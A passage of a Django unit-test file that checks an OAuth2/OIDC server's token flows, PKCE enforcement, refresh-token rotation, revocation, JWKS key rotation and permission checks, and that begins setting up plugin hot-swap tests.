    def test_plain_pkce_post_json_compatibility(self):
        """POST JSON 授权保留旧调用方式，plain PKCE 可换取令牌。"""
        self.client.force_login(self.user)
        verifier = 'plain-verifier-1234567890'
        authorize = self.client.post(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': self.oauth_client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'write',
            'state': 'plain-state', 'code_challenge': verifier,
            'code_challenge_method': 'plain',
        }, content_type='application/json')
        self.assertEqual(authorize.status_code, 200)
        self.assertEqual(authorize.json()['state'], 'plain-state')
        token = self._post_token(
            grant_type='authorization_code', code=authorize.json()['code'],
            redirect_uri=self.REDIRECT_URI, client_id=self.oauth_client.client_id,
            client_secret='client-secret', code_verifier=verifier,
        )
        self.assertEqual(token.status_code, 200)
        self.assertEqual(token.json()['scope'], 'write')

    def test_implicit_flow_uses_url_fragment(self):
        """implicit 通过 URL fragment 返回 access_token 且不下发 refresh_token。"""
        client_row = self._create_client('implicit-spa', ['implicit'], ['read'])
        self.client.force_login(self.user)
        response = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'token', 'client_id': client_row.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read', 'state': 'implicit-state',
        })
        self.assertEqual(response.status_code, 302)
        parsed = urlparse(response['Location'])
        fragment = parse_qs(parsed.fragment)
        self.assertEqual(fragment['state'], ['implicit-state'])
        self.assertEqual(fragment['token_type'], ['Bearer'])
        self.assertTrue(fragment['access_token'][0])
        self.assertTrue(int(fragment['expires_in'][0]) > 0)
        self.assertNotIn('code', fragment)
        self.assertNotIn('refresh_token', fragment)

        userinfo = self.client.get(
            self.USERINFO_URL, HTTP_AUTHORIZATION='Bearer ' + fragment['access_token'][0]
        )
        self.assertEqual(userinfo.status_code, 200)
        self.assertEqual(userinfo.json()['sub'], str(self.user.pk))

    def test_password_grant_with_http_basic_client_auth(self):
        """password grant 使用 Django authenticate，客户端可用 HTTP Basic 认证。"""
        client_row = self._create_client(
            'password-app', ['password', 'refresh_token'], ['read'],
        )
        response = self.client.post(self.TOKEN_URL, {
            'grant_type': 'password', 'username': self.user.username,
            'password': 'pass12345', 'scope': 'read',
        }, content_type='application/json',
            HTTP_AUTHORIZATION=self._basic_header(client_row.client_id, 'client-secret'))
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['scope'], 'read')
        userinfo = self.client.get(
            self.USERINFO_URL, HTTP_AUTHORIZATION='Bearer ' + response.json()['access_token']
        )
        self.assertEqual(userinfo.status_code, 200)
        self.assertEqual(userinfo.json()['username'], self.user.username)

        bad = self.client.post(self.TOKEN_URL, {
            'grant_type': 'password', 'username': self.user.username,
            'password': 'pass12345',
        }, content_type='application/json',
            HTTP_AUTHORIZATION=self._basic_header(client_row.client_id, 'wrong-secret'))
        self.assertEqual(bad.status_code, 401)
        self.assertEqual(bad.json()['error'], 'invalid_client')
        self.assertIn('Basic', bad['WWW-Authenticate'])

    def test_refresh_token_signature_is_verified_and_rotated(self):
        """refresh token 必须验签；合法刷新轮换令牌，旧令牌不可重放。"""
        first = self._post_token(
            grant_type='password', client_id=self.oauth_client.client_id,
            client_secret='client-secret', username=self.user.username,
            password='pass12345', scope='read',
        )
        self.assertEqual(first.status_code, 200)
        refresh_token = first.json()['refresh_token']
        parts = refresh_token.split('.')
        tampered_signature = (
            ('A' if parts[2][0] != 'A' else 'B') + parts[2][1:]
        )
        tampered = '%s.%s.%s' % (parts[0], parts[1], tampered_signature)
        bad = self._post_token(
            grant_type='refresh_token', client_id=self.oauth_client.client_id,
            client_secret='client-secret', refresh_token=tampered,
        )
        self.assertEqual(bad.status_code, 400)
        self.assertEqual(bad.json()['error'], 'invalid_grant')

        rotated = self._post_token(
            grant_type='refresh_token', client_id=self.oauth_client.client_id,
            client_secret='client-secret', refresh_token=refresh_token,
        )
        self.assertEqual(rotated.status_code, 200)
        self.assertNotEqual(rotated.json()['access_token'], first.json()['access_token'])
        self.assertNotEqual(rotated.json()['refresh_token'], refresh_token)

        replay = self._post_token(
            grant_type='refresh_token', client_id=self.oauth_client.client_id,
            client_secret='client-secret', refresh_token=refresh_token,
        )
        self.assertEqual(replay.status_code, 400)
        self.assertEqual(replay.json()['error'], 'invalid_grant')

    def test_explicit_public_flag_overrides_non_empty_secret_hash(self):
        """显式 is_public=True 即使带 hash 也按公开客户端处理并强制 PKCE。"""
        from . import enterprise
        from .models import OAuth2AuthorizationCode

        client = self._create_client(
            'explicit-public', ['authorization_code'], ['read'],
        )
        client.is_public = True
        client.save(update_fields=['is_public'])
        client.refresh_from_db()
        self.assertTrue(client.client_secret_hash)
        self.assertTrue(enterprise.is_public_oauth2_client(client))
        self.assertTrue(enterprise.verify_client_secret(client, 'wrong-secret'))

        self.client.force_login(self.user)
        no_pkce = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
        })
        if no_pkce.status_code == 302:
            error = parse_qs(urlparse(no_pkce['Location']).query)['error']
        else:
            self.assertEqual(no_pkce.status_code, 400)
            error = [no_pkce.json()['error']]
        self.assertEqual(error, ['invalid_request'])
        self.assertEqual(OAuth2AuthorizationCode.objects.filter(client=client).count(), 0)

        code_row = enterprise.create_oauth2_authorization_code(
            client, self.user, self.REDIRECT_URI, ['read'],
        )
        rejected = self._post_token(
            grant_type='authorization_code', code=code_row.code,
            redirect_uri=self.REDIRECT_URI, client_id=client.client_id,
        )
        self.assertEqual(rejected.status_code, 400)
        self.assertEqual(rejected.json()['error'], 'invalid_grant')

        verifier = 'explicit-verifier-' + 'x' * 32
        authorize = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
            'code_challenge': self._pkce_s256(verifier),
            'code_challenge_method': 'S256',
        })
        self.assertEqual(authorize.status_code, 302)
        query = parse_qs(urlparse(authorize['Location']).query)
        token = self._post_token(
            grant_type='authorization_code', code=query['code'][0],
            redirect_uri=self.REDIRECT_URI, client_id=client.client_id,
            code_verifier=verifier,
        )
        self.assertEqual(token.status_code, 200, token.content[:200])
        self.assertTrue(token.json()['access_token'])

    def test_legacy_empty_hash_with_false_flag_is_still_public(self):
        """旧客户端 is_public=False 且 hash 为空仍兼容判公开并强制 PKCE。"""
        from . import enterprise
        from .models import OAuth2AuthorizationCode

        client = self._create_client(
            'legacy-public', ['authorization_code'], ['read'], secret='',
        )
        self.assertFalse(client.is_public)
        self.assertEqual(client.client_secret_hash, '')
        self.assertTrue(enterprise.is_public_oauth2_client(client))
        self.assertTrue(enterprise.verify_client_secret(client, 'any-secret'))

        self.client.force_login(self.user)
        no_pkce = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
        })
        if no_pkce.status_code == 302:
            error = parse_qs(urlparse(no_pkce['Location']).query)['error']
        else:
            self.assertEqual(no_pkce.status_code, 400)
            error = [no_pkce.json()['error']]
        self.assertEqual(error, ['invalid_request'])
        self.assertEqual(OAuth2AuthorizationCode.objects.filter(client=client).count(), 0)

        verifier = 'legacy-verifier-' + 'x' * 32
        authorize = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
            'code_challenge': verifier, 'code_challenge_method': 'plain',
        })
        self.assertEqual(authorize.status_code, 302)
        query = parse_qs(urlparse(authorize['Location']).query)
        token = self._post_token(
            grant_type='authorization_code', code=query['code'][0],
            redirect_uri=self.REDIRECT_URI, client_id=client.client_id,
            code_verifier=verifier,
        )
        self.assertEqual(token.status_code, 200, token.content[:200])
        self.assertTrue(token.json()['access_token'])

    def test_public_client_requires_pkce_for_authorization_code(self):
        """公开客户端授权码必须带 PKCE；S256/plain 合法挑战可正常换取令牌。"""
        from . import enterprise
        from .models import OAuth2AuthorizationCode

        public_client = self._create_client(
            'public-spa', ['authorization_code'], ['read'], secret='',
        )
        self.assertTrue(enterprise.is_public_oauth2_client(public_client))
        self.client.force_login(self.user)

        missing = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': public_client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
        })
        # 有可信 redirect_uri 时 OAuth2 错误走 302 回调，无回调时按 JSON 400 返回。
        if missing.status_code == 302:
            error = parse_qs(urlparse(missing['Location']).query)['error']
        else:
            self.assertEqual(missing.status_code, 400)
            error = [missing.json()['error']]
        self.assertEqual(error, ['invalid_request'])
        self.assertEqual(OAuth2AuthorizationCode.objects.filter(client=public_client).count(), 0)

        # 即便绕过授权端点直接落库无挑战授权码，兑换时也必须拒绝且不得标记为已用。
        code_row = enterprise.create_oauth2_authorization_code(
            public_client, self.user, self.REDIRECT_URI, ['read'],
        )
        missing_pkce_token = self._post_token(
            grant_type='authorization_code', code=code_row.code,
            redirect_uri=self.REDIRECT_URI, client_id=public_client.client_id,
        )
        self.assertEqual(missing_pkce_token.status_code, 400)
        self.assertEqual(missing_pkce_token.json()['error'], 'invalid_grant')
        code_row.refresh_from_db()
        self.assertIsNone(code_row.used_at)

        verifier = 'public-verifier-' + 'x' * 32
        for method, challenge in (
            ('S256', self._pkce_s256(verifier)),
            ('plain', verifier),
        ):
            with self.subTest(method=method):
                authorize = self.client.get(self.AUTHORIZE_URL, {
                    'response_type': 'code', 'client_id': public_client.client_id,
                    'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
                    'code_challenge': challenge, 'code_challenge_method': method,
                })
                self.assertEqual(authorize.status_code, 302)
                query = parse_qs(urlparse(authorize['Location']).query)
                token = self._post_token(
                    grant_type='authorization_code', code=query['code'][0],
                    redirect_uri=self.REDIRECT_URI, client_id=public_client.client_id,
                    code_verifier=verifier,
                )
                self.assertEqual(token.status_code, 200, token.content[:200])
                self.assertTrue(token.json()['access_token'])

    def test_confidential_client_authorization_code_without_pkce_still_succeeds(self):
        """机密客户端不强制 PKCE，旧授权码流程保持可用。"""
        self.client.force_login(self.user)
        authorize = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': self.oauth_client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
        })
        self.assertEqual(authorize.status_code, 302)
        query = parse_qs(urlparse(authorize['Location']).query)
        token = self._post_token(
            grant_type='authorization_code', code=query['code'][0],
            redirect_uri=self.REDIRECT_URI, client_id=self.oauth_client.client_id,
            client_secret='client-secret',
        )
        self.assertEqual(token.status_code, 200, token.content[:200])
        self.assertTrue(token.json()['access_token'])

    def test_refresh_rejects_revoked_record_before_issuing_new_token(self):
        """顺序化竞态：旧 refresh 记录已撤销时 CAS 拒绝，签发前即返回 invalid_grant。"""
        from django.db import transaction
        from django_layuix.rbac import enterprise, enterprise_views
        from .models import OAuth2Token

        first = self._post_token(
            grant_type='password', client_id=self.oauth_client.client_id,
            client_secret='client-secret', username=self.user.username,
            password='pass12345', scope='read',
        )
        self.assertEqual(first.status_code, 200)
        refresh_token = first.json()['refresh_token']
        with transaction.atomic():
            record, payload = enterprise.resolve_oauth2_refresh_token(
                refresh_token, client=self.oauth_client,
            )
        self.assertIsNotNone(record)

        rotated = self._post_token(
            grant_type='refresh_token', client_id=self.oauth_client.client_id,
            client_secret='client-secret', refresh_token=refresh_token,
        )
        self.assertEqual(rotated.status_code, 200)
        record.refresh_from_db()
        self.assertIsNotNone(record.revoked_at)
        count_before = OAuth2Token.objects.count()

        # 模拟并发请求已通过校验但拿到的是被前一请求撤销的旧记录。
        with mock.patch.object(
            enterprise_views, 'resolve_oauth2_refresh_token',
            return_value=(record, payload),
        ):
            replay = self._post_token(
                grant_type='refresh_token', client_id=self.oauth_client.client_id,
                client_secret='client-secret', refresh_token=refresh_token,
            )
        self.assertEqual(replay.status_code, 400)
        self.assertEqual(replay.json()['error'], 'invalid_grant')
        self.assertEqual(OAuth2Token.objects.count(), count_before)

    def test_introspect_active_and_inactive(self):
        """RFC 7662 自省：有效令牌返回标准字段，撤销后只返回 active=false。"""
        token = self._post_token(
            grant_type='client_credentials', client_id=self.oauth_client.client_id,
            client_secret='client-secret', scope='read',
        )
        self.assertEqual(token.status_code, 200)
        access_token = token.json()['access_token']
        data = {
            'token': access_token, 'token_type_hint': 'access_token',
            'client_id': self.oauth_client.client_id, 'client_secret': 'client-secret',
        }
        active = self.client.post(
            self.INTROSPECT_URL, data, content_type='application/json'
        )
        self.assertEqual(active.status_code, 200)
        self.assertTrue(active.json()['active'])
        self.assertEqual(active.json()['client_id'], self.oauth_client.client_id)
        self.assertTrue(active.json()['exp'] > active.json()['iat'])

        revoke = self.client.post(
            self.REVOKE_URL, data, content_type='application/json'
        )
        self.assertEqual(revoke.status_code, 200)
        self.assertEqual(revoke.content, b'')
        inactive = self.client.post(
            self.INTROSPECT_URL, data, content_type='application/json'
        )
        self.assertEqual(inactive.json(), {'active': False})

    def test_device_flow_pending_confirm_success(self):
        """RFC 8628：pending 轮询、登录确认后换取令牌。"""
        client_row = self._create_client(
            'device-app', [self.DEVICE_GRANT], ['read'],
        )
        authorization = self.client.post(self.DEVICE_AUTHORIZE_URL, {
            'client_id': client_row.client_id, 'client_secret': 'client-secret',
            'scope': 'read', 'interval': 0,
        }, content_type='application/json')
        self.assertEqual(authorization.status_code, 200)
        payload = authorization.json()
        self.assertTrue(payload['device_code'])
        self.assertTrue(payload['user_code'])
        self.assertIn('/oauth2/device/confirm/', payload['verification_uri'])
        self.assertEqual(payload['interval'], 0)

        pending = self._post_token(
            grant_type=self.DEVICE_GRANT, client_id=client_row.client_id,
            client_secret='client-secret', device_code=payload['device_code'],
        )
        self.assertEqual(pending.status_code, 400)
        self.assertEqual(pending.json()['error'], 'authorization_pending')

        self.client.force_login(self.user)
        confirm = self.client.post(self.DEVICE_CONFIRM_URL, {
            'user_code': payload['user_code'], 'action': 'approve',
        }, content_type='application/json')
        self.assertEqual(confirm.status_code, 200)
        self.assertEqual(confirm.json()['status'], 'approved')

        success = self._post_token(
            grant_type=self.DEVICE_GRANT, client_id=client_row.client_id,
            client_secret='client-secret', device_code=payload['device_code'],
        )
        self.assertEqual(success.status_code, 200)
        self.assertTrue(success.json()['access_token'])
        userinfo = self.client.get(
            self.USERINFO_URL,
            HTTP_AUTHORIZATION='Bearer ' + success.json()['access_token'],
        )
        self.assertEqual(userinfo.status_code, 200)
        self.assertEqual(userinfo.json()['sub'], str(self.user.pk))

    def test_revoke_refresh_token_cascades_to_access_token(self):
        """撤销 refresh 时同族 access 立即失效，userinfo 返回 401。"""
        token = self._post_token(
            grant_type='password', client_id=self.oauth_client.client_id,
            client_secret='client-secret', username=self.user.username,
            password='pass12345', scope='read',
        )
        self.assertEqual(token.status_code, 200)
        access_token = token.json()['access_token']
        userinfo = self.client.get(
            self.USERINFO_URL, HTTP_AUTHORIZATION='Bearer ' + access_token
        )
        self.assertEqual(userinfo.status_code, 200)

        revoke = self.client.post(self.REVOKE_URL, {
            'token': token.json()['refresh_token'],
            'token_type_hint': 'refresh_token',
            'client_id': self.oauth_client.client_id,
            'client_secret': 'client-secret',
        }, content_type='application/json')
        self.assertEqual(revoke.status_code, 200)
        self.assertEqual(revoke.content, b'')

        userinfo = self.client.get(
            self.USERINFO_URL, HTTP_AUTHORIZATION='Bearer ' + access_token
        )
        self.assertEqual(userinfo.status_code, 401)
        self.assertEqual(userinfo.json()['error'], 'invalid_token')
        introspect = self.client.post(self.INTROSPECT_URL, {
            'token': access_token, 'token_type_hint': 'access_token',
            'client_id': self.oauth_client.client_id,
            'client_secret': 'client-secret',
        }, content_type='application/json')
        self.assertEqual(introspect.json(), {'active': False})

    def test_standard_errors_and_scope_grant_limits(self):
        """标准 error/error_description；scope 与 grant_types 越界均拒绝。"""
        bad_client = self._post_token(
            grant_type='client_credentials', client_id='missing', client_secret='x',
        )
        self.assertEqual(bad_client.status_code, 401)
        self.assertEqual(bad_client.json()['error'], 'invalid_client')
        self.assertTrue(bad_client.json()['error_description'])
        self.assertNotIn('code', bad_client.json())
        self.assertIn('Basic', bad_client['WWW-Authenticate'])

        scope_app = self._create_client('scope-app', ['client_credentials'], ['read'])
        invalid_scope = self._post_token(
            grant_type='client_credentials', client_id=scope_app.client_id,
            client_secret='client-secret', scope='read write',
        )
        self.assertEqual(invalid_scope.json()['error'], 'invalid_scope')

        code_app = self._create_client('code-app', ['authorization_code'], ['read'])
        invalid_grant = self._post_token(
            grant_type='client_credentials', client_id=code_app.client_id,
            client_secret='client-secret', scope='read',
        )
        self.assertEqual(invalid_grant.json()['error'], 'unauthorized_client')

        self.client.force_login(self.user)
        response = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': self.oauth_client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read admin',
        })
        self.assertEqual(response.status_code, 302)
        query = parse_qs(urlparse(response['Location']).query)
        self.assertEqual(query['error'], ['invalid_scope'])

        bad_pkce = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': self.oauth_client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
            'code_challenge': 'abc', 'code_challenge_method': 'S512',
        })
        self.assertEqual(
            parse_qs(urlparse(bad_pkce['Location']).query)['error'], ['invalid_request']
        )
        bad_type = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'id_token', 'client_id': self.oauth_client.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': 'read',
        })
        self.assertEqual(
            parse_qs(urlparse(bad_type['Location']).query)['error'],
            ['unsupported_response_type'],
        )

    def test_oauth2_token_cannot_call_rbac_api(self):
        """OAuth2 token 的 token_use 与项目 AuthToken 隔离，不能调用 RBAC API。"""
        token = self._post_token(
            grant_type='client_credentials', client_id=self.oauth_client.client_id,
            client_secret='client-secret', scope='read',
        )
        self.assertEqual(token.status_code, 200)
        rbac_userinfo = self.client.get(
            '/admin/api/rbac/userinfo/',
            HTTP_AUTHORIZATION='Bearer ' + token.json()['access_token'],
        )
        self.assertEqual(rbac_userinfo.status_code, 401)


class OIDCTests(TestCase):
    """OIDC discovery/JWKS/id_token/RS256 密钥轮换与 oidc:manage 权限边界。"""
    REDIRECT_URI = 'https://client.example/callback'
    AUTHORIZE_URL = '/admin/api/rbac/oauth2/authorize/'
    TOKEN_URL = '/admin/api/rbac/oauth2/token/'
    DISCOVERY_URL = '/admin/api/rbac/oidc/.well-known/openid-configuration'
    JWKS_URL = '/admin/api/rbac/oidc/jwks.json'
    SETTINGS_URL = '/admin/api/rbac/oidc/settings/'
    ROTATE_URL = '/admin/api/rbac/oidc/keys/rotate/'
    ISSUER = 'http://testserver/admin/api/rbac/oidc'

    def setUp(self):
        import tempfile

        from . import oidc
        from .models import OAuth2AuthorizationCode, OAuth2Client, OAuth2SigningKey

        self.oidc = oidc
        self.OAuth2AuthorizationCode = OAuth2AuthorizationCode
        self.OAuth2Client = OAuth2Client
        self.OAuth2SigningKey = OAuth2SigningKey
        self._key_dir = tempfile.TemporaryDirectory()
        self._settings_override = override_settings(
            LAYUI_OIDC_KEY_DIR=self._key_dir.name
        )
        self._settings_override.enable()
        self.addCleanup(self._settings_override.disable)
        self.addCleanup(self._key_dir.cleanup)

        User = get_user_model()
        self.user = User.objects.create_user(
            username='oidc-user', password='pass12345',
            email='oidc@example.com', nickname='OIDC 用户',
        )
        self.oauth_client = self._create_client(
            'oidc-spa',
            ['authorization_code', 'implicit', 'token'],
            ['openid', 'profile', 'email', 'read'],
        )

    def _create_client(self, client_id, grants, scopes, secret='client-secret'):
        return self.OAuth2Client.objects.create(
            client_id=client_id,
            client_secret_hash=hash_client_secret(secret),
            name=client_id,
            redirect_uris=[self.REDIRECT_URI],
            grant_types=list(grants),
            scopes=list(scopes),
        )

    def _authorization_code(self, client_row=None, scopes='openid profile email',
                            nonce='oidc-nonce-123', state='oidc-state'):
        client_row = client_row or self.oauth_client
        self.client.force_login(self.user)
        response = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code', 'client_id': client_row.client_id,
            'redirect_uri': self.REDIRECT_URI, 'scope': scopes,
            'state': state, 'nonce': nonce,
        })
        self.assertEqual(response.status_code, 302)
        query = parse_qs(urlparse(response['Location']).query)
        self.assertTrue(query['code'][0])
        return query['code'][0]

    def _exchange_code(self, code, client_row=None):
        client_row = client_row or self.oauth_client
        return self.client.post(self.TOKEN_URL, {
            'grant_type': 'authorization_code', 'code': code,
            'redirect_uri': self.REDIRECT_URI, 'client_id': client_row.client_id,
            'client_secret': 'client-secret',
        }, content_type='application/json')

    def test_discovery_metadata_and_issuer_are_consistent(self):
        """discovery 端点公开且 issuer 与 id_token 签发侧解析结果完全一致。"""
        from .permission_registry import (
            permission_catalog, permission_for_path, permission_label,
        )

        response = self.client.get(self.DISCOVERY_URL)
        self.assertEqual(response.status_code, 200)
        data = response.json()
        self.assertEqual(data['issuer'], self.ISSUER)
        self.assertTrue(data['issuer'].startswith('http'))
        for field in (
            'authorization_endpoint', 'token_endpoint', 'userinfo_endpoint',
            'jwks_uri', 'revocation_endpoint', 'introspection_endpoint',
            'device_authorization_endpoint',
        ):
            self.assertTrue(data[field], field)
        self.assertEqual(data['id_token_signing_alg_values_supported'], ['RS256'])
        self.assertTrue({'openid', 'profile', 'email'}.issubset(data['scopes_supported']))
        self.assertEqual(data['code_challenge_methods_supported'], ['plain', 'S256'])
        self.assertIn('oidc:manage', permission_catalog())
        self.assertEqual(
            permission_for_path('/static/layui/pages/oidc-settings.html'),
            'oidc:manage',
        )
        self.assertEqual(permission_label('oidc:manage', 'zh-hans'), 'OIDC 密钥管理')

    def test_jwks_exposes_only_public_fields(self):
        """JWKS 包含 kid/alg/use/n/e，且不包含任何私钥字段。"""
        self.oidc.ensure_active_signing_key()
        response = self.client.get(self.JWKS_URL)
        self.assertEqual(response.status_code, 200)
        payload = response.json()
        self.assertTrue(payload['keys'])
        for jwk in payload['keys']:
            self.assertEqual(
                set(jwk), {'kty', 'use', 'alg', 'kid', 'n', 'e'}
            )
            self.assertEqual(jwk['kty'], 'RSA')
            self.assertEqual(jwk['use'], 'sig')
            self.assertEqual(jwk['alg'], 'RS256')
            self.assertTrue(jwk['kid'])
            self.assertTrue(jwk['n'])
            self.assertTrue(jwk['e'])
            self.assertNotIn('d', jwk)
            self.assertFalse(any('private' in key.lower() for key in jwk))

    def test_authorization_code_openid_returns_verifiable_id_token(self):
        """授权码 + openid + nonce 返回 RS256 id_token，claims 可用 JWKS 验签。"""
        code = self._authorization_code()
        row = self.OAuth2AuthorizationCode.objects.get(code=code)
        self.assertEqual(row.nonce, 'oidc-nonce-123')

        response = self._exchange_code(code)
        self.assertEqual(response.status_code, 200)
        payload = response.json()
        self.assertTrue(payload['access_token'])
        self.assertTrue(payload['id_token'])
        verified = self.oidc.verify_id_token(
            payload['id_token'], expected_audience=self.oauth_client.client_id,
            expected_nonce='oidc-nonce-123', expected_issuer=self.ISSUER,
        )
        self.assertIsNotNone(verified)
        self.assertEqual(verified['iss'], self.ISSUER)
        self.assertEqual(verified['sub'], str(self.user.pk))
        self.assertEqual(verified['aud'], self.oauth_client.client_id)
        self.assertGreater(verified['exp'], verified['iat'])
        self.assertIn('auth_time', verified)
        self.assertEqual(
            verified['at_hash'], self.oidc.access_token_hash(payload['access_token'])
        )
        self.assertEqual(verified['c_hash'], self.oidc.code_hash(code))
        self.assertEqual(verified['email'], 'oidc@example.com')
        self.assertEqual(verified['preferred_username'], 'oidc-user')

    def test_implicit_openid_returns_id_token_in_fragment(self):
        """implicit + openid 在 URL fragment 同时返回 access_token 与 id_token。"""
        self.client.force_login(self.user)
        response = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'token id_token',
            'client_id': self.oauth_client.client_id,
            'redirect_uri': self.REDIRECT_URI,
            'scope': 'openid profile',
            'state': 'implicit-oidc-state',
            'nonce': 'implicit-nonce',
        })
        self.assertEqual(response.status_code, 302)
        fragment = parse_qs(urlparse(response['Location']).fragment)
        self.assertEqual(fragment['state'], ['implicit-oidc-state'])
        self.assertTrue(fragment['access_token'][0])
        self.assertNotIn('refresh_token', fragment)
        verified = self.oidc.verify_id_token(
            fragment['id_token'][0], expected_audience=self.oauth_client.client_id,
            expected_nonce='implicit-nonce', expected_issuer=self.ISSUER,
        )
        self.assertIsNotNone(verified)
        self.assertEqual(
            verified['at_hash'],
            self.oidc.access_token_hash(fragment['access_token'][0]),
        )

    def test_without_openid_scope_no_id_token(self):
        """普通 OAuth2 scope 不签发 id_token，令牌仍保持 HS256 流程。"""
        code = self._authorization_code(scopes='read', nonce='unused-nonce')
        response = self._exchange_code(code)
        self.assertEqual(response.status_code, 200)
        self.assertNotIn('id_token', response.json())
        self.assertTrue(response.json()['access_token'])

    def test_rotation_keeps_old_jwks_key_and_old_id_token_valid(self):
        """轮换后新 kid 立即生效，旧公钥仍在 JWKS，旧 id_token 仍可验签。"""
        import base64
        import json
        import time

        old_key = self.oidc.ensure_active_signing_key()
        code = self._authorization_code()
        old_payload = self._exchange_code(code).json()
        old_id_token = old_payload['id_token']
        self.assertIsNotNone(
            self.oidc.verify_id_token(
                old_id_token, expected_audience=self.oauth_client.client_id,
                expected_issuer=self.ISSUER,
            )
        )

        admin = get_user_model().objects.create_superuser(
            username='oidc-admin', password='pass12345', email='oidc-admin@example.com',
        )
        force_login_with_token(self.client, admin)
        rotate = self.client.post(self.ROTATE_URL, {}, content_type='application/json')
        self.assertEqual(rotate.status_code, 200)
        new_kid = rotate.json()['data']['kid']
        self.assertNotEqual(new_kid, old_key.kid)

        current = self.oidc.ensure_active_signing_key()
        self.assertEqual(current.kid, new_kid)
        jwks_kids = {
            jwk['kid'] for jwk in self.client.get(self.JWKS_URL).json()['keys']
        }
        self.assertIn(old_key.kid, jwks_kids)
        self.assertIn(new_kid, jwks_kids)
        self.assertIsNotNone(
            self.oidc.verify_id_token(
                old_id_token, expected_audience=self.oauth_client.client_id,
                expected_issuer=self.ISSUER,
            )
        )

        now_ts = int(time.time())
        new_token = self.oidc.sign_id_token({
            'iss': self.ISSUER, 'sub': str(self.user.pk),
            'aud': self.oauth_client.client_id, 'iat': now_ts,
            'exp': now_ts + 3600, 'auth_time': now_ts,
        })
        header = json.loads(
            base64.urlsafe_b64decode(new_token.split('.')[0] + '==').decode('utf-8')
        )
        self.assertEqual(header['alg'], 'RS256')
        self.assertEqual(header['kid'], new_kid)
        self.assertEqual(header['typ'], 'JWT')

        settings_response = self.client.get(self.SETTINGS_URL)
        self.assertEqual(settings_response.status_code, 200)
        settings_data = settings_response.json()['data']
        self.assertEqual(settings_data['active_kid'], new_kid)
        self.assertNotIn('private_key_path', json.dumps(settings_data))
        self.assertNotIn('private_key_pem', json.dumps(settings_data))
        self.assertEqual(
            self.OAuth2SigningKey.objects.get(kid=old_key.kid).status, 'retired'
        )

    def test_oidc_manage_endpoints_require_permission(self):
        """未授权用户访问 settings/rotate 返回 403，且不产生密钥文件。"""
        plain = get_user_model().objects.create_user(
            username='oidc-plain', password='pass12345',
        )
        force_login_with_token(self.client, plain)
        settings = self.client.get(self.SETTINGS_URL)
        self.assertEqual(settings.status_code, 403)
        rotate = self.client.post(self.ROTATE_URL, {}, content_type='application/json')
        self.assertEqual(rotate.status_code, 403)
        self.assertEqual(self.OAuth2SigningKey.objects.count(), 0)


class PluginHotSwapTests(TestCase):
    """插件完整热插拔：代码级加载/重载/卸载、URL 注册表、安装 API 与依赖环。"""

    PLUGIN_KEY = 'hotswap_demo'
    PACKAGE = 'hotswap_demo_plugin'

    def setUp(self):
        import json
        import os
        import shutil
        import sys
        import tempfile

        self._json = json
        self._os = os
        self._shutil = shutil
        self._sys = sys
        User = get_user_model()
        self.admin = User.objects.create_superuser(
            username='hotswap_admin', email='hotswap@example.com', password='pass12345'
        )
        self.temp_dir = tempfile.mkdtemp(prefix='layuix_hotswap_')
        sys.path.insert(0, self.temp_dir)
        self._write_plugin('1.0.0')

    def tearDown(self):
        from django_layuix.rbac import plugins as plugin_module
        from .plugin_loader import is_code_loaded, unload_plugin_code

        for key in (self.PLUGIN_KEY, 'bad_plugin_xyz', 'cycle_alpha', 'legacy_plugin'):
            try:
                if is_code_loaded(key):
                    unload_plugin_code(key)
            except Exception:
                pass
            plugin_module.unregister_plugin_urls(key)
            try:
                unregister_plugin(key)
            except Exception:
                pass
            plugin_module._PLUGIN_CLASSES.pop(key, None)
            plugin_module._PLUGINS.pop(key, None)
            plugin_module._PLUGIN_MODULE_PATHS.pop(key, None)
        for name in list(self._sys.modules):
            if name.startswith(self.PACKAGE):
                self._sys.modules.pop(name, None)
        if self.temp_dir in self._sys.path:
            self._sys.path.remove(self.temp_dir)
        self._shutil.rmtree(self.temp_dir, ignore_errors=True)

    def _plugin_dir(self):
        return self._os.path.join(self.temp_dir, self.PACKAGE)

    def _write_plugin(self, version, dependencies='()'):
        """写入一个临时 PluginConfig 包，返回其导入路径。"""
        package_dir = self._plugin_dir()
        self._os.makedirs(package_dir, exist_ok=True)
        with open(self._os.path.join(package_dir, '__init__.py'), 'w', encoding='utf-8') as fh:
            fh.write('# -*- coding: utf-8 -*-\n')
        apps_file = self._os.path.join(package_dir, 'apps.py')
        with open(apps_file, 'w', encoding='utf-8') as fh:
            fh.write(
                '# -*- coding: utf-8 -*-\n'
                'from django_layuix.plugins import PluginConfig\n\n\n'
                'class DemoHotSwapConfig(PluginConfig):\n'
                "    name = 'hotswap_demo'\n"
                "    label = 'hotswap_demo'\n"
                "    plugin_key = 'hotswap_demo'\n"
                "    plugin_name = '热插拔演示'\n"
                "    plugin_version = '%s'\n"
                "    plugin_api_prefix = '/admin/api/hotswap/'\n"
                '    plugin_dependencies = %s\n'
